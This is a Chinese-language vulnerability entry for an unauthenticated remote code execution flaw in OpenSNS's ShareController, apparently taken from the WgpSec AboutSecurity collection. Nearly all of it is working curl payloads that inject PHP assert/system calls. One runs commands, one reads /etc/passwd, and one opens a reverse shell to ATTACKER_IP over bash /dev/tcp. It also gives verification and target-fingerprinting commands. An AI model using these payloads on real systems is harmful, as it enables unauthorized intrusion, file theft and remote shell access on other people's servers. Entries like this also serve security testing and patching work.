---
title: OpenSNS ShareController 远程命令执行漏洞
severity: critical
product: opensns
versions: OpenSNS
keywords: OPENSNS-SHARE-RCE, rce, code_injection, 无需认证, 国产, OpenSNS, opensns
entry: 构造 GET 请求到 /index.php?s=weibo/Share/shareBox
verified: false
sources: WgpSec AboutSecurity · Vuln/web/opensns/OPENSNS-SHARE-RCE.md
---

## 指纹

- OpenSNS
- opensns

## 漏洞描述

OpenSNS 的 `ShareController.class.php` 存在远程命令执行漏洞。攻击者可通过构造特殊的 `query` 参数调用 `Schedule` 模型的 `_validationFieldItem` 方法，利用 `assert` 函数执行任意 PHP 代码（包括 `system()` 命令）。

## 影响版本

- OpenSNS

## 前置条件

- 无需认证

## 利用步骤

1. 构造 GET 请求到 `/index.php?s=weibo/Share/shareBox`
2. 在 `query` 参数中注入调用链
3. 通过 assert + system 执行命令

## Payload

### 执行命令

```bash
curl -s "http://target/index.php?s=weibo/Share/shareBox&query=app=Common%26model=Schedule%26method=runSchedule%26id[status]=1%26id[method]=Schedule-%3E_validationFieldItem%26id[4]=function%26[6][]=%26id[0]=cmd%26id[1]=assert%26id[args]=cmd=system('id')"
```

### 读取文件

```bash
curl -s "http://target/index.php?s=weibo/Share/shareBox&query=app=Common%26model=Schedule%26method=runSchedule%26id[status]=1%26id[method]=Schedule-%3E_validationFieldItem%26id[4]=function%26[6][]=%26id[0]=cmd%26id[1]=assert%26id[args]=cmd=system('cat+/etc/passwd')"
```

### 反弹 Shell

```bash
curl -s "http://target/index.php?s=weibo/Share/shareBox&query=app=Common%26model=Schedule%26method=runSchedule%26id[status]=1%26id[method]=Schedule-%3E_validationFieldItem%26id[4]=function%26[6][]=%26id[0]=cmd%26id[1]=assert%26id[args]=cmd=system('bash+-c+\"bash+-i+>%26+/dev/tcp/ATTACKER_IP/4444+0>%261\"')"
```

## 验证方法

```bash
curl -s "http://target/index.php?s=weibo/Share/shareBox&query=app=Common%26model=Schedule%26method=runSchedule%26id[status]=1%26id[method]=Schedule-%3E_validationFieldItem%26id[4]=function%26[6][]=%26id[0]=cmd%26id[1]=assert%26id[args]=cmd=system('id')" | grep "uid="
```

## 指纹确认

```bash
curl -s "http://target/" | grep -i "OpenSNS"
```

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/opensns/OPENSNS-SHARE-RCE.md`
